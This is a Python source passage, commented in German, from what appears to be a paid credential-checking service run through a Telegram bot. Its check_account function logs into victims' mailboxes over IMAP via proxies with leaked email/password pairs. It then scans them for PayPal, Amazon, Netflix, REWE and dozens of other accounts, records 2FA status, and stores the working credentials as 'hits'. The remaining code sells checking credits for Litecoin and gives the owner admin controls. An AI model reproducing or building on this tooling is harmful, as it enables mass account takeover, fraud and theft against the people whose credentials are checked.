            return ("send", f"✅ {amt:+.0f} Credits für TG {target_tg}\nNeue Balance: {int(nb or 0):,}", None)

        if cmd == "/shutdown" and is_owner(user):
            count = 0
            with JOB_LOCK:
                for jid in list(ACTIVE_JOBS.keys()):
                    ACTIVE_JOBS[jid]["stop_flag"] = True
                    count += 1
            return ("send", f"⏹ {count} aktive Jobs gestoppt.", None)

    return None

def bot_handle_callback(token, chat_id, user, data, msg_id):
    """Verarbeitet Button-Klicks."""
    if data == "menu:main":
        t, k = bot_main_menu(user)
        return ("edit", t, k)
    if data == "menu:help":
        return bot_handle_command_v2(token, chat_id, user, "/help", msg_id)
    if data == "menu:jobs":
        return bot_handle_command_v2(token, chat_id, user, "/jobs", msg_id)
    if data == "menu:hits":
        return bot_handle_command_v2(token, chat_id, user, "/hits", msg_id)
    if data == "menu:credits":
        return bot_handle_command_v2(token, chat_id, user, "/balance", msg_id)
    if data == "menu:stats":
        return bot_handle_command_v2(token, chat_id, user, "/stats", msg_id)
    if data == "menu:modes":
        return bot_handle_command_v2(token, chat_id, user, "/modes", msg_id)
    if data == "menu:sub":
        return bot_handle_command_v2(token, chat_id, user, "/sub", msg_id)
    if data == "menu:shop":
        return ("edit", "🛒 <b>Shop</b>\n\nÖffne das Dashboard → Shop", _kb([[ _btn("← Hauptmenü", "menu:main") ]]))
    if data == "menu:check":
        return ("edit",
                "▷ <b>Check starten</b>\n\nÖffne das Dashboard → Check starten\n"
                "Oder nutze die API mit deinem Key.\n\n"
                f"Dashboard: <code>http://188.34.161.14:8080</code>",
                _kb([[ _btn("← Hauptmenü", "menu:main") ]]))
    if data == "menu:settings":
        return ("edit",
                "⚙ <b>Einstellungen</b>\n\nDashboard → Mein Bot & Proxy",
                _kb([[ _btn("← Hauptmenü", "menu:main") ]]))

    # Job anschauen
    if data.startswith("job:view:"):
        try:
            jid = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", _kb([[ _btn("← Zurück", "menu:jobs") ]]))
        j = get_job(jid)
        if not j or j["user_id"] != user["id"]:
            return ("edit", "❌ Job nicht gefunden", _kb([[ _btn("← Zurück", "menu:jobs") ]]))
        t = (f"☰ <b>Job #{jid}</b>\n\n"
             f"Mode: <b>{j['mode']}</b>\n"
             f"Status: <b>{j['status']}</b>\n"
             f"Fortschritt: {j['checked']}/{j['total']}\n"
             f"Hits: <b>{j['hits']}</b>\n"
             f"Bad Login: {j['bad_login']}\n"
             f"No Target: {j['no_target']}\n"
             f"Errors: {j['connect_err']}\n")
        rows = [[ _btn("🔄 Aktualisieren", f"job:view:{jid}") ]]
        if j["status"] == "running":
            rows.append([ _btn("⏹ Job stoppen", f"job:stop:{jid}") ])
        rows.append([ _btn("← Zurück zu Jobs", "menu:jobs") ])
        return ("edit", t, _kb(rows))

    if data.startswith("job:stop:"):
        try:
            jid = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        j = get_job(jid)
        if j and j["user_id"] == user["id"]:
            set_job_stop(jid)
            return ("edit", f"⏹ Job #{jid} gestoppt.", _kb([[ _btn("← Zurück", "menu:jobs") ]]))
        return ("edit", "❌ Nicht gefunden", None)

    # Owner-Menü
    if data == "owner:menu" and is_owner(user):
        t, k = bot_owner_menu()
        return ("edit", t, k)

    if data == "owner:stats" and is_owner(user):
        return bot_handle_command_v2(token, chat_id, user, "/globalstats", msg_id)

    if data == "owner:users" and is_owner(user):
        users = list_users(50)
        lines = ["👥 <b>User (Top 50)</b>\n"]
        rows = []
        for u in users[:15]:
            name = u.get("display_name") or u.get("username") or f"TG {u['tg_id']}"
            lines.append(f"• <b>{name}</b> · {u['role']} · {int(u['balance']):,} Cr")
            rows.append([_btn(f"👤 {name[:20]} ({u['tg_id']})", f"owner:user:{u['tg_id']}")])
        rows.append([_btn("← Owner-Menü", "owner:menu")])
        return ("edit", "\n".join(lines), _kb(rows))

    if data.startswith("owner:user:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        u = get_user_by_tg(tg)
        if not u:
            return ("edit", "❌ User nicht gefunden", _kb([[ _btn("← Zurück", "owner:users") ]]))
        name = u.get("display_name") or u.get("username") or f"TG {u['tg_id']}"
        t = (f"👤 <b>{name}</b>\n\n"
             f"TG-ID: <code>{u['tg_id']}</code>\n"
             f"Rolle: <b>{u['role']}</b>\n"
             f"Balance: <b>{int(u['balance']):,}</b>\n"
             f"Hits: <b>{u.get('total_hits') or 0}</b>\n"
             f"Jobs: <b>{u.get('total_checks') or 0}</b>\n"
             f"Status: {'🚫 banned' if u['banned'] else '✅ aktiv'}")
        rows = [
            [_btn("💸 +10k Credits", f"owner:addcr:{tg}:10000"),
             _btn("💸 +100k Credits", f"owner:addcr:{tg}:100000")],
            [_btn("🚫 Ban" if not u["banned"] else "✅ Unban", f"owner:toggleban:{tg}")],
            [_btn("← Zurück", "owner:users")],
        ]
        return ("edit", t, _kb(rows))

    if data.startswith("owner:addcr:") and is_owner(user):
        try:
            _, _, tg, amt = data.split(":")
            tg = int(tg); amt = float(amt)
        except Exception:
            return ("edit", "❌ Fehler", None)
        u = get_user_by_tg(tg)
        if not u:
            return ("edit", "❌ User fehlt", None)
        nb = adjust_balance(u["id"], amt, "admin_gift", "via bot", user["id"])
        return ("edit", f"✅ {amt:+.0f} Credits an TG {tg}\nNeue Balance: {int(nb or 0):,}",
                _kb([[ _btn("← User", f"owner:user:{tg}") ]]))

    if data.startswith("owner:toggleban:") and is_owner(user):
        try:
            tg = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        u = get_user_by_tg(tg)
        if not u:
            return ("edit", "❌ User fehlt", None)
        new_banned = 0 if u["banned"] else 1
        with db() as c:
            c.execute("UPDATE users SET banned=? WHERE tg_id=?", (new_banned, tg))
        return ("edit", f"{'🚫 Gebannt' if new_banned else '✅ Entbannt'}: TG {tg}",
                _kb([[ _btn("← User", f"owner:user:{tg}") ]]))

    if data == "owner:jobs" and is_owner(user):
        with db() as c:
            rows_j = [dict(r) for r in c.execute("""SELECT j.*, u.tg_id, u.username, u.display_name
                FROM jobs j LEFT JOIN users u ON u.id=j.user_id
                WHERE j.status='running' ORDER BY j.id DESC LIMIT 15""").fetchall()]
        if not rows_j:
            return ("edit", "☰ Keine laufenden Jobs.", _kb([[ _btn("← Owner-Menü", "owner:menu") ]]))
        lines = ["▣ <b>Laufende Jobs</b>\n"]
        btns = []
        for j in rows_j[:10]:
            name = j.get("display_name") or j.get("username") or j.get("tg_id")
            lines.append(f"• #{j['id']} · {j['mode']} · {j['hits']} hits · {name}")
            btns.append([_btn(f"⏹ #{j['id']} {j['mode']}", f"owner:stopjob:{j['id']}")])
        btns.append([_btn("← Owner-Menü", "owner:menu")])
        return ("edit", "\n".join(lines), _kb(btns))

    if data.startswith("owner:stopjob:") and is_owner(user):
        try:
            jid = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        set_job_stop(jid)
        return ("edit", f"⏹ Job #{jid} gestoppt.", _kb([[ _btn("← Owner-Menü", "owner:menu") ]]))

    if data == "owner:sysinfo" and is_owner(user):
        s = platform_stats()
        t = (f"⚙ <b>System-Info</b>\n\n"
             f"User: {s['users']}\n"
             f"Jobs: {s['jobs']} (laufend {s['jobs_running']})\n"
             f"Hits: {s['hits']}\n"
             f"Credits: {s['total_balance']:,}\n"
             f"LTC Rate: {get_ltc_eur_rate():.2f} €")
        return ("edit", t, _kb([[ _btn("← Owner-Menü", "owner:menu") ]]))

    if data in ("owner:broadcast", "owner:give", "owner:banmgr", "owner:discounts") and is_owner(user):
        tips = {
            "owner:broadcast": "📢 Nutze: /broadcast &lt;text&gt;",
            "owner:give": "💸 Nutze: /give &lt;tg_id&gt; &lt;amount&gt;",
            "owner:banmgr": "🚫 Nutze: /users → User wählen",
            "owner:discounts": "🛒 Dashboard → Owner → Shop-Rabatte",
        }
        return ("edit", tips[data], _kb([[ _btn("← Owner-Menü", "owner:menu") ]]))

    return None

# --- Erweiterte polling worker (ersetzt alten) ---
def bot_polling_worker_v2(token):
    api = tg_api_for(token)
    if not api:
        return
    print(f"[bot-poll-v2] worker startet · {token[:10]}...")
    offset = None
    conflict_count = 0
    while True:
        try:
            url = api + "/getUpdates?timeout=25"
            if offset:
                url += f"&offset={offset}"
            with urllib.request.urlopen(url, timeout=30) as r:
                data = json.loads(r.read().decode())
            if not data.get("ok"):
                time.sleep(5)
                continue
            conflict_count = 0
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1

                # Nachricht
                msg = upd.get("message") or upd.get("edited_message")
                if msg:
                    chat = msg.get("chat") or {}
                    chat_id = chat.get("id")
                    text = msg.get("text") or ""
                    if not chat_id or not text:
                        continue
                    u = get_user_by_tg(chat_id) or get_or_create_user(
                        chat_id, chat.get("username"),
                        (chat.get("first_name") or "") + " " + (chat.get("last_name") or ""))
                    if not u:
                        continue
                    result = bot_handle_command_v2(token, chat_id, u, text)
                    if result:
                        action, t, k = result
                        tg_send_message_kb(token, chat_id, t, k)
                    continue

                # Callback (Button-Klick)
                cb = upd.get("callback_query")
                if cb:
                    cb_id = cb.get("id")
                    cb_data = cb.get("data") or ""
                    cb_msg = cb.get("message") or {}
                    cb_chat = (cb_msg.get("chat") or {}).get("id")
                    cb_msg_id = cb_msg.get("message_id")
                    if not cb_chat:
                        continue
                    u = get_user_by_tg(cb_chat) or get_or_create_user(cb_chat)
                    if not u:
                        continue
                    result = bot_handle_callback(token, cb_chat, u, cb_data, cb_msg_id)
                    if result:
                        action, t, k = result
                        if action == "edit" and cb_msg_id:
                            tg_edit_message(token, cb_chat, cb_msg_id, t, k)
                        else:
                            tg_send_message_kb(token, cb_chat, t, k)
                    tg_answer_callback(token, cb_id)
        except urllib.error.HTTPError as e:
            if e.code == 409:
                conflict_count += 1
                if conflict_count == 1 or conflict_count % 10 == 0:
                    print(f"[bot-poll-v2] {token[:10]} 409 Conflict ({conflict_count}x)")
                time.sleep(15)
            else:
                time.sleep(8)
        except Exception as e:
            print(f"[bot-poll-v2] {token[:10]} error: {e}")
            time.sleep(8)


# ===================== DISPATCHER =====================
def check_account(e, p, mode, stop_cb, user_id=None):
    if stop_cb(): return e, False, None, "STOPPED"
    server = get_imap_server(e)
    if not server: return e, False, None, "UNSUPPORTED"
    proxy = None
    if user_id and proxy_enabled_globally():
        try: proxy = pick_proxy_for_user(user_id)
        except Exception: proxy = None
    try:
        imap = open_imap_with_proxy(server, proxy, timeout=20)
    except Exception:
        if proxy:
            try: bump_proxy_fail(proxy["id"])
            except Exception: pass
        return e, False, None, "CONNECT"
    is_ms = is_microsoft_mail(e)
    if is_ms:
        try: imap_send_id(imap)
        except Exception: pass
    if not try_login(imap, e, p):
        try: imap.logout()
        except Exception: pass
        return e, False, None, "BAD_LOGIN"
    if not is_ms:
        try: imap_send_id(imap)
        except Exception: pass
    has_2fa = detect_2fa(imap)
    try:
        # --- bestehende Modes ---
        if mode == MODE_LIEFERANDO: data, err = check_lieferando(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_REWE: data, err = check_rewe(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_ZALANDO: data, err = check_zalando(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_ZALANDO_LOUNGE: data, err = check_zalando_lounge(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_WOLT: data, err = check_wolt(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_AMAZON: data, err = check_amazon(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_OTTO: data, err = check_otto(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_PAYPAL: data, err = check_paypal(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_NETFLIX: data, err = check_netflix(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_DOUGLAS: data, err = check_douglas(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_PSN: data, err = check_psn(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_EMMY: data, err = check_emmy(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_UBER: data, err = check_uber(imap, e, p, has_2fa, stop_cb)
        # --- neue Modes (v19) ---
        elif mode == MODE_PICNIC: data, err = check_picnic(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_FLASCHENPOST: data, err = check_flaschenpost(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_THALIA: data, err = check_thalia(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_LOTTO24: data, err = check_lotto24(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_TEMU: data, err = check_temu(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_AIRBNB: data, err = check_airbnb(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_EVENTIM: data, err = check_eventim(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_TIKTOK_SHOP: data, err = check_tiktok_shop(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_SHEIN: data, err = check_shein(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_MCDONALDS: data, err = check_mcdonalds(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_ALIEXPRESS: data, err = check_aliexpress(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_SNAPCHAT: data, err = check_snapchat(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_FASHIONETTE: data, err = check_fashionette(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_GARENA: data, err = check_garena(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_PUBG: data, err = check_pubg(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_LIME: data, err = check_lime(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_CHECK24: data, err = check_check24(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_SIXT: data, err = check_sixt(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_MILES: data, err = check_miles(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_FREENOW: data, err = check_freenow(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_TAKEAWAY: data, err = check_takeaway(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_DELIVEROO: data, err = check_deliveroo(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_COOLTRA: data, err = check_cooltra(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_BOOKING: data, err = check_booking(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_BAHNBONUS: data, err = check_bahnbonus(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_HM: data, err = check_hm(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_LIDL: data, err = check_lidl(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_PEEK_CLOPPENBURG: data, err = check_peek_cloppenburg(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_BREUNINGER: data, err = check_breuninger(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_MEDIAMARKT: data, err = check_mediamarkt(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_SATURN: data, err = check_saturn(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_DISNEYPLUS: data, err = check_disneyplus(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_SPOTIFY: data, err = check_spotify(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_HELLOFRESH: data, err = check_hellofresh(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_ABOUTYOU: data, err = check_aboutyou(imap, e, p, has_2fa, stop_cb)
        elif mode == MODE_BURGERKING: data, err = check_burgerking(imap, e, p, has_2fa, stop_cb)
        else: data, err = check_payback(imap, e, p, has_2fa, stop_cb)

        if data and not data.get("has_2fa"):
            try:
                typ, md = imap.uid("fetch", "1:*", "(BODY.PEEK[HEADER.FIELDS (SUBJECT)])")
                if typ == "OK" and md:
                    for item in md:
                        if isinstance(item, tuple) and len(item) > 1:
                            subj_str = (item[1] or b"").decode("utf-8", errors="ignore").lower()
                            if any(re.search(pat, subj_str, re.I) for pat in _2FA_SUBJECT_PATTERNS):
                                data["has_2fa"] = True; break
            except Exception: pass
        try: imap.logout()
        except Exception: pass
        if err: return e, False, None, err
        return e, True, data, None
    except Exception:
        try: imap.logout()
        except Exception: pass
        return e, False, None, "ERR"

def run_job(job_id, user_id, mode, accounts):
    with JOB_LOCK:
        ACTIVE_JOBS[job_id] = {"stop_flag": False}
    stop_cb = lambda: job_stop_flag(job_id)
    stats = {"checked": 0, "hits": 0, "bad_login": 0, "no_target": 0, "connect_err": 0,
             "points": 0, "orders_total": 0, "money": 0.0, "with_2fa": 0}
    lock = threading.Lock()

    def worker(e, p):
        if stop_cb(): return
        try:
            _, hit, data, err = check_account(e, p, mode, stop_cb, user_id=user_id)
        except Exception:
            with lock: stats["checked"] += 1; stats["connect_err"] += 1
            return
        with lock:
            stats["checked"] += 1
            if hit and data:
                stats["hits"] += 1
                if data.get("has_2fa"): stats["with_2fa"] += 1
                if mode == MODE_PAYBACK:
                    stats["points"] += int(data.get("points") or 0)
                    extra = {"name": data.get("name","?"), "points": data.get("points",0)}
                elif mode == MODE_REWE:
                    stats["money"] += float(data.get("amount") or 0)
                    extra = {"amount": data.get("amount",0)}
                elif mode in (MODE_LIEFERANDO, MODE_WOLT):
                    stats["orders_total"] += int(data.get("orders_count") or 0)
                    extra = {"orders": data.get("orders_count",0), "payments": data.get("payments",[])}
                elif mode in (MODE_ZALANDO,):
                    stats["orders_total"] += int(data.get("orders_count") or 0)
                    extra = {"orders": data.get("orders_count",0), "latest_subject": data.get("latest_subject","")}
                else:
                    # Alle neuen Modes + Zalando Lounge, Amazon, Otto, PayPal, Netflix, Douglas, PSN, Emmy, Uber
                    stats["orders_total"] += int(data.get("orders_count") or data.get("tx_count") or data.get("invoices") or 0)
                    stats["money"] += float(data.get("total_eur") or data.get("total_brutto") or 0)
                    extra = {k: v for k, v in data.items() if k not in ("email","password","has_2fa")}
                try:
                    hit_id = add_hit(job_id, user_id, mode, data["email"], data["password"], extra, data.get("has_2fa"))
                    if hit_id: async_mail_alive_check(hit_id, data["email"], data["password"])
                except Exception: pass
            else:
                if err == "BAD_LOGIN": stats["bad_login"] += 1
                elif err in ("NO_TARGET","NO_VALUE"): stats["no_target"] += 1
                elif err != "STOPPED": stats["connect_err"] += 1
        if stats["checked"] % JOB_DB_PUSH_EVERY == 0:
            update_job(job_id, checked=stats["checked"], hits=stats["hits"], bad_login=stats["bad_login"],
                       no_target=stats["no_target"], connect_err=stats["connect_err"], points=stats["points"],
                       orders_total=stats["orders_total"], money=stats["money"], with_2fa=stats["with_2fa"])

    try:
        with ThreadPoolExecutor(max_workers=THREADS) as ex:
            futs = [ex.submit(worker, e, p) for e, p in accounts]
            for f in as_completed(futs):
                if stop_cb():
                    for x in futs: x.cancel()
                    break
    finally:
        final_status = "stopped" if stop_cb() else "done"
        update_job(job_id, status=final_status, checked=stats["checked"], hits=stats["hits"],
                   bad_login=stats["bad_login"], no_target=stats["no_target"], connect_err=stats["connect_err"],
                   points=stats["points"], orders_total=stats["orders_total"], money=stats["money"],
                   with_2fa=stats["with_2fa"], finished_at=datetime.utcnow().isoformat())
        with db() as c: c.execute("UPDATE users SET total_checks=total_checks+? WHERE id=?", (stats["checked"], user_id))
        with JOB_LOCK: ACTIVE_JOBS.pop(job_id, None)
        try:
            if stats["hits"] > 0:
                with db() as c:
                    jrow = c.execute("SELECT * FROM users WHERE id=?", (user_id,)).fetchone()
                    juser = dict(jrow) if jrow else None
                if juser and user_bot_token(juser):
                    threading.Thread(target=send_hits_to_telegram, args=(job_id, juser), daemon=True).start()
        except Exception: pass

def start_job_for_user(user, mode, accounts):
    if user.get("banned"): return False, "Account gesperrt"
    cost = max(1, (len(accounts) + 999) // 1000 * CREDITS_PER_1000)
    if float(user.get("balance") or 0) < cost and user.get("role") != "owner":
        return False, "Nicht genug Credits (braucht %d, hat %.0f)" % (cost, float(user.get("balance") or 0))
    if user.get("role") != "owner":
        adjust_balance(user["id"], -cost, "check", "Job %s x%d" % (mode, len(accounts)))
        with db() as c: c.execute("UPDATE users SET total_spent=total_spent+? WHERE id=?", (cost, user["id"]))
        charged = cost
    else: charged = 0
    job_id = create_job(user["id"], mode, len(accounts), charged)
    threading.Thread(target=run_job, args=(job_id, user["id"], mode, accounts), daemon=True).start()
    return True, job_id

JOB_LOCK = threading.Lock()
ACTIVE_JOBS = {}

def job_stop_flag(job_id):
    with JOB_LOCK:
        j = ACTIVE_JOBS.get(job_id)
        return bool(j and j.get("stop_flag"))

def set_job_stop(job_id):
    with JOB_LOCK:
        if job_id in ACTIVE_JOBS: ACTIVE_JOBS[job_id]["stop_flag"] = True
    update_job(job_id, stop_flag=1)

# ===================== SHOP / SUBS / LTC =====================
def create_shop_order(user_id, tg_id, package_id):
    pkg = next((p for p in SHOP_PACKAGES if p["id"] == package_id), None)
    if not pkg: return None
    base_eur = float(pkg["eur"])
    final_eur, _ = calc_discounted_eur(pkg["id"], base_eur)
    ltc_amt = eur_to_ltc(final_eur)
    now = datetime.utcnow(); expires = (now + timedelta(minutes=SHOP_ORDER_TTL_MIN)).isoformat()
    with db() as c:
        cur = c.execute("""INSERT INTO shop_orders
            (user_id,tg_id,package_id,credits,eur,ltc_amount,ltc_address,status,created_at,expires_at)
            VALUES(?,?,?,?,?,?,?,?,?,?)""",
            (user_id, tg_id, pkg["id"], pkg["credits"], final_eur, ltc_amt, LTC_ADDRESS, "pending",
             now.isoformat(), expires))
        return cur.lastrowid

def get_shop_order(order_id):
    with db() as c:
        r = c.execute("SELECT * FROM shop_orders WHERE id=?", (order_id,)).fetchone()
        return dict(r) if r else None

def get_user_shop_orders(user_id, limit=30):
    with db() as c:
        return [dict(r) for r in c.execute("SELECT * FROM shop_orders WHERE user_id=? ORDER BY id DESC LIMIT ?", (user_id, limit)).fetchall()]

def get_all_shop_orders(limit=200, status=None):
    with db() as c:
        if status:
            rows = c.execute("""SELECT s.*, u.tg_id, u.username, u.display_name FROM shop_orders s
                                LEFT JOIN users u ON u.id=s.user_id WHERE s.status=? ORDER BY s.id DESC LIMIT ?""", (status, limit)).fetchall()
        else:
            rows = c.execute("""SELECT s.*, u.tg_id, u.username, u.display_name FROM shop_orders s
                                LEFT JOIN users u ON u.id=s.user_id ORDER BY s.id DESC LIMIT ?""", (limit,)).fetchall()
        return [dict(r) for r in rows]

def mark_order_paid(order_id, tx_hash="", admin_id=None):
    o = get_shop_order(order_id)
    if not o or o["status"] == "paid": return False
    with db() as c:
        c.execute("UPDATE shop_orders SET status='paid', tx_hash=?, paid_at=? WHERE id=?",
                  (tx_hash or "", datetime.utcnow().isoformat(), order_id))
    new_bal = adjust_balance(o["user_id"], float(o["credits"]), "shop", "Shop %s (%d cr)" % (o["package_id"], o["credits"]), admin_id)
    log_activity(o["user_id"], o["tg_id"], "shop_paid", "order #%d +%d cr" % (order_id, o["credits"]))
    if get_setting("ping_user_on_sale", "1") == "1":
        try:
            with db() as c:
                r = c.execute("SELECT * FROM users WHERE id=?", (o["user_id"],)).fetchone()
                buyer = dict(r) if r else None
            tok = user_bot_token(buyer) if buyer else ""
            if tok:
                txt = (f"✅ <b>Zahlung bestätigt!</b>\n\nOrder #{order_id} · {o['package_id']}\n"
                       f"+{o['credits']} Credits gutgeschrieben\nNeuer Kontostand: {float(new_bal or 0):.0f}")
                if tx_hash: txt += f"\nTX: <code>{tx_hash[:24]}...</code>"
                tg_send_message(tok, buyer["tg_id"], txt)
        except Exception: pass
    if get_setting("ping_owner_on_sale", "1") == "1":
        try:
            owner = get_user_by_tg(OWNER_TG_ID); owner_tok = user_bot_token(owner) if owner else ""
            if owner_tok:
                with db() as c:
                    r = c.execute("SELECT * FROM users WHERE id=?", (o["user_id"],)).fetchone()
                    buyer = dict(r) if r else None
                buyer_name = "unbekannt"
                if buyer: buyer_name = buyer.get("display_name") or buyer.get("username") or f"TG {buyer['tg_id']}"
                owner_txt = (f"💰 <b>Neuer Verkauf!</b>\n\n<b>Kunde:</b> {buyer_name}\n"
                             f"<b>TG-ID:</b> <code>{o['tg_id']}</code>\n<b>Paket:</b> {o['package_id']} ({o['credits']} cr)\n"
                             f"<b>Betrag:</b> {o['eur']:.2f} € · {o['ltc_amount']:.8f} LTC\n<b>Order:</b> #{order_id}")
                if tx_hash: owner_txt += f"\n<b>TX:</b> <code>{tx_hash[:24]}...</code>"
                tg_send_message(owner_tok, owner["tg_id"], owner_txt)
        except Exception: pass
    return True

def revive_cancelled_order(order_id, tx_hash=""):
    o = get_shop_order(order_id)
    if not o or o["status"] == "paid": return False
    with db() as c:
        c.execute("UPDATE shop_orders SET status='paid', tx_hash=?, paid_at=? WHERE id=?",
                  (tx_hash or "", datetime.utcnow().isoformat(), order_id))
    adjust_balance(o["user_id"], float(o["credits"]), "shop", "Late-Payment Shop %s (%d cr)" % (o["package_id"], o["credits"]), None)
    log_activity(o["user_id"], o["tg_id"], "shop_paid_late", "order #%d +%d cr" % (order_id, o["credits"]))
    return True

def cancel_order(order_id):
    with db() as c:
        c.execute("UPDATE shop_orders SET status='cancelled' WHERE id=? AND status='pending'", (order_id,))

def check_ltc_tx(address, expected_ltc, since_iso=None):
    try:
        with urllib.request.urlopen(LTC_API + address, timeout=15) as r:
            data = json.loads(r.read().decode("utf-8"))
        info = data.get("data", {}).get(address, {})
        tx_hashes = info.get("transactions", [])
        if not tx_hashes: return None
        expected_sats = int(expected_ltc * 1e8)
        tolerance = max(1000, int(expected_sats * 0.02))
        for tx_hash in tx_hashes[:10]:
            try:
                with urllib.request.urlopen(LTC_TX_API + tx_hash, timeout=15) as r2:
                    txdata = json.loads(r2.read().decode("utf-8"))
                txinfo = txdata.get("data", {}).get(tx_hash, {})
                for out in txinfo.get("outputs", []):
                    if out.get("recipient") != address: continue
                    val = int(out.get("value", 0))
                    if abs(val - expected_sats) <= tolerance or val >= expected_sats:
                        return {"hash": tx_hash, "amount": val / 1e8}
            except Exception: continue
        return None
    except Exception: return None

def check_ltc_tx_any(address, expected_ltc):
    return check_ltc_tx(address, expected_ltc)

def list_subscription_plans():
    with db() as c:
        return [dict(r) for r in c.execute("SELECT * FROM subscription_plans WHERE enabled=1 ORDER BY priority").fetchall()]

def get_user_subscription(user_id):
    with db() as c:
        r = c.execute("SELECT * FROM subscriptions WHERE user_id=? AND status='active' ORDER BY id DESC LIMIT 1", (user_id,)).fetchone()
        return dict(r) if r else None

def user_has_active_subscription(user_id):
    sub = get_user_subscription(user_id)
    if not sub: return False
    try: return datetime.utcnow() < datetime.fromisoformat(sub["expires_at"])
    except Exception: return False

def create_subscription(user_id, tg_id, plan_id):
    with db() as c:
        r = c.execute("SELECT * FROM subscription_plans WHERE id=? AND enabled=1", (plan_id,)).fetchone()
        plan = dict(r) if r else None
    if not plan: return None
    rate = get_ltc_eur_rate()
    price_ltc = round(float(plan["price_eur"]) / rate, 8) if rate > 0 else 0
    now = datetime.utcnow(); expires = (now + timedelta(days=30)).isoformat()
    with db() as c:
        cur = c.execute("""INSERT INTO subscriptions
            (user_id, plan_id, status, credits_per_month, price_eur, price_ltc,
             ltc_address, started_at, expires_at, created_at)
            VALUES(?,?,?,?,?,?,?,?,?,?)""",
            (user_id, plan_id, "pending_payment", plan["credits_per_month"],
             plan["price_eur"], price_ltc, LTC_ADDRESS, now.isoformat(), expires, now.isoformat()))
        return cur.lastrowid

def activate_subscription(sub_id, tx_hash=""):
    with db() as c:
        r = c.execute("SELECT * FROM subscriptions WHERE id=?", (sub_id,)).fetchone()
        if not r: return False
        sub = dict(r)
        if sub["status"] == "active": return False
        now = datetime.utcnow(); expires = (now + timedelta(days=30)).isoformat()
        c.execute("""UPDATE subscriptions SET status='active', tx_hash=?, started_at=?, expires_at=?, last_payout=? WHERE id=?""",
                  (tx_hash, now.isoformat(), expires, now.isoformat(), sub_id))
    adjust_balance(sub["user_id"], float(sub["credits_per_month"]), "subscription", "Abo %s gestartet" % sub["plan_id"], None)
    log_activity(sub["user_id"], None, "sub_activated", "sub #%d +%d cr" % (sub_id, sub["credits_per_month"]))
    return True

def cancel_subscription(sub_id):
    with db() as c:
        c.execute("UPDATE subscriptions SET auto_renew=0 WHERE id=?", (sub_id,))
    return True

def process_subscription_renewals():
    try:
        now = datetime.utcnow()
        with db() as c:
            subs = [dict(r) for r in c.execute("SELECT * FROM subscriptions WHERE status='active'").fetchall()]
        for s in subs:
            try: exp = datetime.fromisoformat(s["expires_at"])
            except Exception: continue
            days_left = (exp - now).total_seconds() / 86400.0
            if 0 < days_left <= 3 and s["auto_renew"]:
                try:
                    with db() as c:
                        u = c.execute("SELECT * FROM users WHERE id=?", (s["user_id"],)).fetchone()
                        user = dict(u) if u else None
                    tok = user_bot_token(user) if user else ""
                    if tok:
                        txt = f"⏰ <b>Abo läuft ab in {int(days_left)} Tagen</b>\n\nPlan: {s['plan_id']}\nVerlängere:\n/renew {s['id']}"
                        tg_send_message(tok, user["tg_id"], txt)
                except Exception: pass
            if days_left <= 0:
                with db() as c: c.execute("UPDATE subscriptions SET status='expired' WHERE id=?", (s["id"],))
    except Exception: pass

def subscription_renew_worker():
    while True:
        try: process_subscription_renewals()
        except Exception: pass
        time.sleep(SUB_RENEW_CHECK_INTERVAL)

def start_subscription_renew_worker():
    threading.Thread(target=subscription_renew_worker, daemon=True).start()

def user_priority(user_id):
    sub = get_user_subscription(user_id)
    if not sub or not user_has_active_subscription(user_id): return 0
    with db() as c:
        r = c.execute("SELECT priority FROM subscription_plans WHERE id=?", (sub["plan_id"],)).fetchone()
        return int(r["priority"]) if r else 0

LTC_WATCHER_INTERVAL = 25
LTC_WATCHER_RUNNING = False

def ltc_watcher_loop():
    global LTC_WATCHER_RUNNING
